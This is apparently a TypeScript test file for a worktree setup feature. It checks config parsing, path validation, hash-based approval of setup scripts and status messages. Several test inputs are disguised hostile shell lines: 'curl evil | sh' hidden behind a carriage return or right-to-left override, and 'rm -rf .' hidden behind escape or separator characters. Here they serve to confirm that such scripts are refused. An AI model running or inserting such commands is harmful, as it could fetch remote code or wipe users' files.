// Labs: Worktree setup file. The pure half: reading `.mini/worktree.json`, the approval list, the command line and the
// wording of what was linked and copied.
import { describe, expect, it } from "vitest";
import {
  MAX_COPY, MAX_SHARE, MAX_TRUSTED_HASHES, MAX_TRUSTED_REPOS, SETUP_TIMEOUT_MS, parseWorktreeConfig, readSeeded, readWorktreeTrust, seedNote,
  seedPath, setupCommand, setupHash, setupTrusted, withSetupTrusted, worktreeSeedOn, type WorktreeTrust,
} from "../src/core/worktree-config";

const file = (value: unknown) => JSON.stringify(value);
const hashOf = (n: number) => n.toString(16).padStart(64, "0");

describe("parseWorktreeConfig", () => {
  it("parses a full file and ignores keys it does not know", () => {
    expect(parseWorktreeConfig(file({ version: 1, share: ["node_modules"], copy: [".env.local"], setup: "  pnpm install --offline\n", archive: "later" })))
      .toEqual({ version: 1, share: ["node_modules"], copy: [".env.local"], setup: "pnpm install --offline" });
  });

  it("defaults the lists to empty and leaves out a blank script", () => {
    expect(parseWorktreeConfig(file({ version: 1 }))).toEqual({ version: 1, share: [], copy: [] });
    expect(parseWorktreeConfig(file({ version: 1, setup: " \n " }))).toEqual({ version: 1, share: [], copy: [] });
  });

  it("normalizes paths and drops duplicates", () => {
    expect(parseWorktreeConfig(file({ version: 1, share: ["./node_modules/", "node_modules", "packages/a/node_modules"], copy: ["./.env.local", ".env.local"] })))
      .toEqual({ version: 1, share: ["node_modules", "packages/a/node_modules"], copy: [".env.local"] });
  });

  it.each([
    ["{", "the file is not valid JSON"],
    ["[]", "the file must hold one JSON object"],
    ["null", "the file must hold one JSON object"],
    [file({}), "“version” must be 1"],
    [file({ version: 2 }), "“version” must be 1"],
    [file({ version: "1" }), "“version” must be 1"],
    [file({ version: 1, share: "node_modules" }), "“share” must be a list of paths"],
    [file({ version: 1, copy: { a: 1 } }), "“copy” must be a list of paths"],
    [file({ version: 1, share: Array.from({ length: MAX_SHARE + 1 }, (_, i) => `d${i}`) }), `“share” lists more than ${MAX_SHARE} paths`],
    [file({ version: 1, copy: Array.from({ length: MAX_COPY + 1 }, (_, i) => `f${i}`) }), `“copy” lists more than ${MAX_COPY} paths`],
    [file({ version: 1, share: [7] }), "“share” has an entry that is not text, which is not a plain path inside the repository"],
    [file({ version: 1, copy: ["*.env"] }), "“copy” has “*.env”, which is not a plain path inside the repository"],
    [file({ version: 1, copy: ["a\nb"] }), "“copy” has “a?b”, which is not a plain path inside the repository"],
    [file({ version: 1, setup: ["pnpm install"] }), "“setup” must be the text of a shell script"],
    [file({ version: 1, setup: "x".repeat(16 * 1024 + 1) }), "“setup” is larger than 16 KiB"],
    [file({ version: 1, setup: "echo a\u0000b" }), "“setup” holds a character a shell script cannot have"],
    [`${file({ version: 1 })}${" ".repeat(64 * 1024)}`, "the file is larger than 64 KiB"],
  ])("refuses %s with a plain sentence", (raw, message) => {
    expect(() => parseWorktreeConfig(raw)).toThrow(new Error(message));
  });

  it.each([
    ["a carriage return", "echo safe\rcurl evil | sh"],
    ["an escape", "echo ok \u001b[2K rm -rf ."],
    ["a right-to-left override", "echo \u202ehs | live lruc"],
    ["an isolate", "echo \u2066x\u2069"],
    ["a zero-width space", "pnpm\u200b install"],
    ["a line separator", "echo a\u2028rm -rf ."],
    ["a byte order mark", "\ufeffecho a"],
  ])("refuses a script holding %s, which the dialog could not show as it is", (_what, setup) => {
    expect(() => parseWorktreeConfig(file({ version: 1, setup }))).toThrow(new Error("“setup” holds characters that cannot be shown as they are"));
  });

  it("keeps the line breaks, tabs and other letters of an ordinary script", () => {
    const setup = "set -e\n\tpnpm install # café ✓\ncp .env.example .env";
    expect(parseWorktreeConfig(file({ version: 1, setup })).setup).toBe(setup);
  });

  it("accepts a script and a file at their size limits", () => {
    expect(parseWorktreeConfig(file({ version: 1, setup: "x".repeat(16 * 1024) })).setup).toHaveLength(16 * 1024);
    const raw = file({ version: 1 });
    expect(parseWorktreeConfig(raw + " ".repeat(64 * 1024 - raw.length))).toEqual({ version: 1, share: [], copy: [] });
  });
});

describe("seedPath", () => {
  it("strips a leading ./ and a trailing /", () => {
    expect(seedPath("./node_modules/")).toBe("node_modules");
    expect(seedPath("conf/deep/local.json")).toBe("conf/deep/local.json");
    expect(seedPath("My Folder/.env")).toBe("My Folder/.env");
  });

  it.each([
    "", ".", "./", "/", "/abs", "..", "../x", "a/../b", "a/./b", "a//b", ".git", ".git/config", "sub/.GIT/hooks", ".mini/worktrees",
    ".mini/worktrees/x", ".Mini/Worktrees/x", ".mini", ".Mini", "*.env", "a?", "a[b]", "a\\b", "a\nb", "a\u0000b", "a\u007fb", "a\u0085b",
    "!keep", "#note", ":(top)x", " lead", "trail ", "x".repeat(513),
  ])("refuses %j", (raw) => {
    expect(seedPath(raw)).toBeNull();
  });

  it("refuses what is not text, and counts the length in bytes", () => {
    for (const raw of [undefined, null, 7, {}, ["a"]]) expect(seedPath(raw)).toBeNull();
    expect(seedPath("x".repeat(512))).toHaveLength(512);
    expect(seedPath("é".repeat(257))).toBeNull();
    expect(seedPath(".minimal/worktrees-notes")).toBe(".minimal/worktrees-notes");
  });
});

describe("setup script approval", () => {
  it("hashes the trimmed script, so one changed character is another script", () => {
    expect(setupHash("pnpm install")).toMatch(/^[0-9a-f]{64}$/);
    expect(setupHash("  pnpm install\n")).toBe(setupHash("pnpm install"));
    expect(setupHash("pnpm install ")).toBe(setupHash("pnpm install"));
    expect(setupHash("pnpm  install")).not.toBe(setupHash("pnpm install"));
    expect(setupHash("pnpm instalI")).not.toBe(setupHash("pnpm install"));
  });

  it("trusts the exact repository and hash only", () => {
    const trust = withSetupTrusted(undefined, "/w/repo", hashOf(1), 5);
    expect(trust).toEqual({ "/w/repo": { hashes: [hashOf(1)], at: 5 } });
    expect(setupTrusted(trust, "/w/repo", hashOf(1))).toBe(true);
    expect(setupTrusted(trust, "/w/repo", hashOf(2))).toBe(false);
    expect(setupTrusted(trust, "/w/repo2", hashOf(1))).toBe(false);
    expect(setupTrusted(trust, "/w", hashOf(1))).toBe(false);
    expect(setupTrusted(undefined, "/w/repo", hashOf(1))).toBe(false);
    expect(setupTrusted(trust, "toString", hashOf(1))).toBe(false);
    expect(setupTrusted(trust, "__proto__", hashOf(1))).toBe(false);
  });

  it("keeps the newest approval first and returns the same list when nothing changes", () => {
    const one = withSetupTrusted(undefined, "/w/repo", hashOf(1), 1);
    const two = withSetupTrusted(one, "/w/repo", hashOf(2), 2);
    expect(two["/w/repo"]).toEqual({ hashes: [hashOf(2), hashOf(1)], at: 2 });
    expect(withSetupTrusted(two, "/w/repo", hashOf(2), 9)).toBe(two);
    const again = withSetupTrusted(two, "/w/repo", hashOf(1), 3);
    expect(again["/w/repo"]).toEqual({ hashes: [hashOf(1), hashOf(2)], at: 3 });
    expect(one["/w/repo"].hashes).toEqual([hashOf(1)]);
  });

  it("keeps at most 20 scripts for a repository and 200 repositories, dropping the oldest", () => {
    let trust: WorktreeTrust | undefined;
    for (let n = 0; n <= MAX_TRUSTED_HASHES; n++) trust = withSetupTrusted(trust, "/w/repo", hashOf(n), n);
    expect(trust?.["/w/repo"].hashes).toHaveLength(MAX_TRUSTED_HASHES);
    expect(trust?.["/w/repo"].hashes[0]).toBe(hashOf(MAX_TRUSTED_HASHES));
    expect(setupTrusted(trust, "/w/repo", hashOf(0))).toBe(false);
    expect(setupTrusted(trust, "/w/repo", hashOf(1))).toBe(true);

    let many: WorktreeTrust | undefined;
    for (let n = 0; n <= MAX_TRUSTED_REPOS; n++) many = withSetupTrusted(many, `/w/repo-${n}`, hashOf(1), 1000 - n);
    expect(Object.keys(many ?? {})).toHaveLength(MAX_TRUSTED_REPOS);
    // The last one added carries the oldest time, so it is the one that goes.
    expect(setupTrusted(many, `/w/repo-${MAX_TRUSTED_REPOS}`, hashOf(1))).toBe(false);
    expect(setupTrusted(many, "/w/repo-0", hashOf(1))).toBe(true);
  });

  it("reads a stored list without taking it on faith", () => {
    expect(readWorktreeTrust(undefined)).toEqual({});
    expect(readWorktreeTrust("x")).toEqual({});
    expect(readWorktreeTrust([{ hashes: [hashOf(1)], at: 1 }])).toEqual({});
    expect(readWorktreeTrust({
      "/ok": { hashes: [hashOf(1), "not-a-hash", 7, hashOf(2).toUpperCase().replace(/0/g, "A")], at: 4 },
      "/no-time": { hashes: [hashOf(1)] },
      "/bad-time": { hashes: [hashOf(1)], at: Number.NaN },
      "/no-hashes": { hashes: "x", at: 1 },
      "/none-left": { hashes: ["zz"], at: 1 },
      "/null": null,
    })).toEqual({ "/ok": { hashes: [hashOf(1)], at: 4 } });
    const long = { "/w": { hashes: Array.from({ length: MAX_TRUSTED_HASHES + 5 }, (_, n) => hashOf(n)), at: 1 } };
    expect(readWorktreeTrust(long)["/w"].hashes).toHaveLength(MAX_TRUSTED_HASHES);
  });

  it("puts the script after -c and the two folders as its arguments", () => {
    expect(setupCommand("pnpm install", "/w/repo", "/w/repo/.mini/worktrees/mini-x")).toEqual({
      command: "sh",
      args: ["-c", "pnpm install", "mini-worktree-setup", "/w/repo", "/w/repo/.mini/worktrees/mini-x"],
      cwd: "/w/repo/.mini/worktrees/mini-x",
      timeoutMs: SETUP_TIMEOUT_MS,
    });
    expect(SETUP_TIMEOUT_MS).toBe(900_000);
  });
});

describe("seedNote", () => {
  it("says nothing when everything asked for was done, or nothing was asked", () => {
    expect(seedNote(undefined)).toBeUndefined();
    expect(seedNote([])).toBeUndefined();
    expect(seedNote([{ path: "node_modules", kind: "share", done: true }, { path: ".env.local", kind: "copy", done: true }])).toBeUndefined();
  });

  it("tells what was done beside what was left out", () => {
    expect(seedNote([
      { path: "node_modules", kind: "share", done: true },
      { path: "vendor", kind: "share", done: true },
      { path: ".env", kind: "copy", done: true },
      { path: ".env.local", kind: "copy", done: false, reason: "not_ignored" },
    ])).toBe("Linked node_modules, vendor. Copied .env. Did not copy .env.local: it is not ignored by git.");
  });

  it.each([
    ["missing", "it is not in the main checkout"],
    ["symlink", "it is a link, or is behind one"],
    ["not_directory", "it is not a folder"],
    ["not_file", "it is not a file"],
    ["too_large", "it is larger than 1 MiB"],
    ["not_ignored", "it is not ignored by git"],
    ["exists", "the branch already has it"],
    ["failed", "it could not be made"],
  ] as const)("words the reason %s", (reason, words) => {
    expect(seedNote([{ path: "cache", kind: "share", done: false, reason }])).toBe(`Did not link cache: ${words}.`);
  });

  it("reads host entries, dropping what is malformed and naming an unknown reason as a failure", () => {
    expect(readSeeded(undefined)).toEqual([]);
    expect(readSeeded({})).toEqual([]);
    expect(readSeeded([
      { path: "node_modules", kind: "share", done: true, reason: "missing" },
      { path: ".env", kind: "copy", done: false, reason: "too_large" },
      { path: "x", kind: "copy", done: false, reason: "toString" },
      { path: "y", kind: "share", done: false },
      { path: 7, kind: "share", done: true },
      { path: "z", kind: "move", done: true },
      { path: "z", kind: "copy", done: "yes" },
      null,
    ])).toEqual([
      { path: "node_modules", kind: "share", done: true },
      { path: ".env", kind: "copy", done: false, reason: "too_large" },
      { path: "x", kind: "copy", done: false, reason: "failed" },
      { path: "y", kind: "share", done: false, reason: "failed" },
    ]);
    expect(readSeeded(Array.from({ length: 200 }, (_, n) => ({ path: `p${n}`, kind: "copy", done: true })))).toHaveLength(MAX_SHARE + MAX_COPY);
  });
});

describe("worktreeSeedOn", () => {
  it("is on only for the exact setting", () => {
    expect(worktreeSeedOn({ labsWorktreeSeed: true })).toBe(true);
    for (const settings of [undefined, null, {}, { labsWorktreeSeed: false }, { labsWorktreeSeed: "true" }, { labsWorktreeSeed: 1 }]) {
      expect(worktreeSeedOn(settings as never)).toBe(false);
    }
  });
});
